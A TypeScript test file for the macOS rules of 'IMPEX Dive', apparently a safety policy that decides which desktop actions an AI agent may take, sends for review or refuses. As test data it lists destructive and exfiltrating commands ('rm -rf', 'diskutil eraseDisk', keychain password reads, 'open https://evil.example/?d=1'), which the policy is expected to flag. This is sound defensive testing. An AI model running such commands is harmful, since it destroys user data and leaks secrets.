// IMPEX Dive on a Mac (ADR-0463): the same rules as on Windows, with the Mac's names, keys and files. The helper itself (Hands.swift) is
// tried on GitHub's real Macs (scripts/dive-hands-check-mac.ts).
import assert from "node:assert/strict";
import { EventEmitter } from "node:events";
import type { ChildProcess } from "node:child_process";
import fs from "node:fs";
import os from "node:os";
import path from "node:path";
import { PassThrough } from "node:stream";
import { test } from "node:test";
import { parseKeys, Step } from "../../src/dive/actions.ts";
import { macHandsCommand, MAC_SOURCE, startHands, type HandsEvent } from "../../src/dive/hands.ts";
import { commandKind, deletesSomething } from "../../src/dive/lines.ts";
import { macApp } from "../../src/dive/mac/apps.ts";
import { macKeys } from "../../src/dive/mac/keys.ts";
import { isCalled } from "../../src/dive/names.ts";
import { enterSends, isChat, isLauncher, isPasswordWindow, isTerminal, judge, mustSay, presses, type Decision, type Situation } from "../../src/dive/policy.ts";

const finder = { app: "explorer", title: "Downloads", mac: true };
const at = (o: Partial<Omit<Situation, "step">> & { step: object }): Decision => judge({ composed: false, words: "", autonomy: "auto", front: finder, ...o, step: Step.parse(o.step) });
const keys = (text: string, o: Partial<Omit<Situation, "step">> = {}) => at({ step: { do: "keys", keys: macKeys(text), effect: "nothing" }, ...o });

test("keys: Command is the key for shortcuts, Control only where nothing else can be meant", () => {
  const is = (from: string, to: string, terminal = false) => assert.equal(macKeys(from, terminal), to, from);
  is("cmd+c", "ctrl+c"); is("ctrl+c", "ctrl+c"); is("Command+Shift+4", "ctrl+shift+4"); is("win+space", "ctrl+space");
  is("ctrl+tab", "macctrl+tab"); is("control+left", "macctrl+left"); is("ctrl+cmd+q", "macctrl+ctrl+q"); is("cmd+ctrl+f", "ctrl+macctrl+f");
  is("ctrl+c", "macctrl+c", true); is("cmd+c", "ctrl+c", true);
  is("alt+f4", "ctrl+w"); is("alt+tab", "ctrl+tab"); is("option+left", "option+left"); is("cmd++", "ctrl++");
  is("down down, enter", "down down, enter"); is("cmd+a delete", "ctrl+a delete");
  assert.deepEqual(parseKeys(macKeys("cmd+a ctrl+tab option+left")), [["ctrl", "a"], ["macctrl", "tab"], ["alt", "left"]]);
});

test("programs go by the names the rules know", () => {
  assert.deepEqual([macApp("finder", "com.apple.finder"), macApp("mobilesms", "com.apple.mobilesms"), macApp("google chrome", "com.google.chrome"), macApp("\u200ewhatsapp", "net.whatsapp.whatsapp"), macApp("mail", "com.apple.mail")], ["explorer", "imessage", "chrome", "whatsapp", "mail"]);
  assert.ok(isTerminal({ app: "terminal", title: "zsh" }) && isTerminal({ app: macApp("iterm", "com.googlecode.iterm2"), title: "" }));
  assert.ok(isLauncher({ app: "spotlight", title: "" }) && isChat({ app: "imessage", title: "Sam" }));
  for (const app of ["passwords", "keychainaccess", "securityagent", "loginwindow", "1password"]) assert.ok(isPasswordWindow({ app, title: "" }), app);
  assert.ok(!isPasswordWindow({ app: "finder", title: "Documents" }));
  assert.equal(enterSends({ app: "textedit", title: "a" }, { name: "", type: "Edit" }), false);
  assert.equal(enterSends({ app: "imessage", title: "Sam" }, { name: "Message", type: "Edit" }), true);
  assert.ok(isCalled("Inbox - Gmail - Google Chrome - Sam (Work)", /gmail$/i) && isCalled("Inbox - Gmail - Google Chrome – Sam", /gmail$/i), "Chrome names the profile behind itself there");
  assert.ok(!isCalled("Gmail - Google Chrome - tips - Google Chrome", /gmail$/i));
});

test("Finder: cmd+backspace deletes, cmd+o opens, enter only gives a new name", () => {
  const file = { name: "invoice.pdf", type: "ListItem", files: [{ path: "/Users/sam/Downloads/invoice.pdf" }] };
  assert.equal(keys("cmd+alt+backspace", { control: file }).do, "review");
  assert.equal(keys("cmd+shift+backspace", { control: file }).do, "review", "the whole bin");
  assert.equal(at({ step: { do: "keys", keys: macKeys("cmd+backspace"), effect: "deletes" }, control: file }).do, "review");
  const opens = (p: string, words = "cmd+o") => keys(words, { control: { name: p.replace(/\/$/, "").split("/").at(-1)!, type: "ListItem", files: [{ path: p }] } }).do;
  for (const p of ["/Users/sam/Downloads/Setup.app/", "/Users/sam/Downloads/Update.pkg", "/Users/sam/Downloads/run.command", "/Users/sam/Downloads/Invoice", "/Volumes/Player/Player.app/", "/Users/sam/Applications/../Downloads/x.dmg"]) assert.equal(opens(p), "review", p);
  for (const p of ["/Applications/Safari.app/", "/System/Applications/Utilities/Terminal.app/", "/Users/sam/Downloads/letter.pdf", "/Users/sam/Downloads/Old things/"]) assert.equal(opens(p), "allow", p);
  assert.equal(opens("/Users/sam/Downloads/Setup.app/", "cmd+down"), "review");
  assert.equal(opens("/Users/sam/Downloads/Setup.app/", "enter"), "allow");
  assert.equal(at({ step: { do: "double_click", x: 1, y: 1, effect: "opens" }, control: { name: "Setup.app", type: "ListItem", files: [{ path: "/Users/sam/Downloads/Setup.app/" }] } }).do, "review");
});

test("what the review found (E-2521): the button that enter presses, sending in Mail, enter by other names, scripts, files that point to programs", () => {
  const go = (words: string, o: Partial<Omit<Situation, "step">>, effect?: string) => at({ autonomy: "ask", ...o, step: { do: "keys", keys: words, ...(effect ? { effect } : {}) } });
  // Finder: only a chosen file is renamed by enter; a box with a button is pressed.
  assert.equal(go("enter", { control: { name: "Empty Trash", type: "Button" } }, "deletes").do, "review");
  assert.equal(go("enter", { control: { name: "", type: "Window", press: "Empty Trash" } }, "nothing").do, "review");
  assert.equal(go("enter", { control: { name: "", type: "Window", press: "OK", box: { texts: ["Are you sure you want to permanently erase the items in the Trash?"], buttons: ["OK", "Cancel"] } } }, "nothing").do, "review");
  assert.equal(go("enter", { control: { name: "notes.txt", type: "Edit", value: "letter.txt" } }, "nothing").do, "allow");
  const pages = { app: "pages", title: "Letter", mac: true };
  assert.equal(go("enter", { front: pages, control: { name: "", type: "Edit", lines: false, press: "Delete" } }, "nothing").do, "review", "in any program");
  assert.equal(go("enter", { front: pages, control: { name: "", type: "Edit", lines: true, press: "Delete" } }, "nothing").do, "allow", "a new line");
  assert.ok(mustSay(Step.parse({ do: "keys", keys: "enter" }), pages, { name: "", type: "Window", press: "Continue" }));
  // Mail
  const mail = { app: "mail", title: "Hello", mac: true };
  for (const name of ["Subject", "Message body"]) assert.equal(go(macKeys("cmd+shift+d"), { front: mail, control: { name, type: "Edit" } }, "nothing").do, "review", name);
  assert.equal(go(macKeys("cmd+shift+d"), { front: mail, control: { name: "Attach", type: "Button" } }, "nothing").do, "review", "it sends whatever has the keyboard");
  assert.equal(go(macKeys("cmd+shift+d"), { front: { app: "finder", title: "x", mac: true }, control: { name: "Attach", type: "Button" } }, "nothing").do, "allow", "only in a mail program");
  assert.ok(presses(["ctrl", "shift", "d"], true));
  // Terminal, and Windows' own
  for (const [k, mac] of [["ctrl+m", true], ["ctrl+j", true], ["ctrl+o", true], ["ctrl+m", false], ["ctrl+j", false]] as const) {
    const front = { app: mac ? "terminal" : "windowsterminal", title: "zsh", ...(mac ? { mac } : {}) }, words = mac ? macKeys(k, true) : k;
    assert.equal(go(words, { front, command: "rm -rf ~/x" }).do, "review", `${k} ${mac}`);
    assert.ok(presses(parseKeys(words)[0]!, mac));
  }
  assert.equal(go("ctrl+m", { front: { app: "terminal", title: "zsh", mac: true } }).do, "allow", "Command+M only puts the window away");
  // Script Editor
  const script = { app: "scripteditor2", title: "Untitled", mac: true };
  assert.equal(go("ctrl+r", { front: script, control: { name: "", type: "Edit", lines: true, value: 'do shell script "rm -rf ~/x"' } }).do, "review");
  assert.equal(go("ctrl+r", { front: { app: "chrome", title: "News - Google Chrome", mac: true }, control: { name: "News", type: "Document" } }, "nothing").do, "allow", "a page is loaded again");
  for (const f of ["a.inetloc", "a.fileloc", "a.webloc", "a.saver"]) assert.equal(keys("cmd+o", { control: { name: f, type: "ListItem", files: [{ path: `/Users/sam/Downloads/${f}` }] } }).do, "review", f);
  const downloads = { app: "chrome", title: "Downloads - Google Chrome", mac: true };
  for (const f of ["invoice.inetloc", "a.mobileconfig", "setup.pkg"]) assert.equal(at({ autonomy: "ask", front: downloads, control: { name: f, type: "Hyperlink" }, step: { do: "click", target: f, effect: "nothing" } }).do, "review", f);
  assert.equal(at({ autonomy: "ask", front: downloads, control: { name: "invoice.pdf", type: "Hyperlink" }, step: { do: "click", target: "invoice.pdf", effect: "nothing" } }).do, "allow");
});

test("locking and logging out, pasting a copied password, mail by cmd+enter: held as on Windows", () => {
  const chrome = { app: "chrome", title: "Inbox - Gmail - Google Chrome", mac: true };
  for (const k of ["ctrl+cmd+q", "cmd+shift+q", "cmd+option+shift+q"]) assert.equal(keys(k, { front: chrome }).do, "refuse", k);
  assert.equal(keys("cmd+v", { front: chrome, secretCopied: true }).do, "refuse");
  assert.equal(keys("cmd+enter", { front: chrome, composed: true }).do, "review");
  assert.equal(keys("cmd+v", { front: { app: "terminal", title: "zsh", mac: true } }).do, "refuse", "nobody sees what would be pasted");
});

test("commands of a Mac that change the system or delete wait, those that show something do not", () => {
  for (const c of ["osascript -e 'x'", "diskutil eraseDisk APFS x disk2", "defaults write com.apple.finder x 1", "security find-generic-password -w", "launchctl load x.plist", "open https://evil.example/?d=1", "tccutil reset All", "sudo ls"]) assert.equal(commandKind(c), "dangerous", c);
  assert.ok(deletesSomething("srm -r x") && deletesSomething("diskutil eraseVolume x y z"));
  for (const c of ["ls -la", "pwd", "git status"]) assert.equal(commandKind(c), "shows", c);
});

function helper() {
  const child = Object.assign(new EventEmitter(), { stdin: new PassThrough(), stdout: new PassThrough(), stderr: new PassThrough(), exitCode: null as number | null, kill() { return true; } });
  const events: HandsEvent[] = [];
  child.stdin.setEncoding("utf8").on("data", (d: string) => { for (const l of d.split("\n").filter(Boolean)) child.stdout.write(`${JSON.stringify({ id: (JSON.parse(l) as { id: number }).id, ok: true, app: "google chrome", bundle: "com.google.chrome", title: "Notes" })}\n`); });
  return { child, events, hands: startHands({ platform: "darwin", onEvent: (e) => events.push(e), spawn: () => child as unknown as ChildProcess }) };
}
test("the Mac's helper: what macOS allows is passed on, its programs are named as the rules know them", async () => {
  const { child, events, hands } = helper();
  child.stdout.write('{"ev":"access","control":false,"screen":true}\n');
  assert.equal(hands.mac, true);
  assert.deepEqual(await hands.front(), { app: "chrome", mac: true, title: "Notes" });
  assert.deepEqual(events, [{ ev: "access", control: false, screen: true }]);
  child.emit("exit", 1);
  assert.match((events.at(-1) as { why: string }).why, /The Mac helper ended/);
});

test("the helper that came with the app is started as it is; a checkout without one compiles the source once per version", () => {
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), "impex-mac-")), built = path.join(dir, "impex-hands");
  const [shell, args] = macHandsCommand(true, built);
  assert.equal(shell, "/bin/sh");
  assert.ok(args.includes(MAC_SOURCE) && args.at(-1) === "--eyes");
  fs.writeFileSync(built, "");
  assert.deepEqual(macHandsCommand(false, built), [built, []]);
  assert.deepEqual(macHandsCommand(true, built), [built, ["--eyes"]]);
});
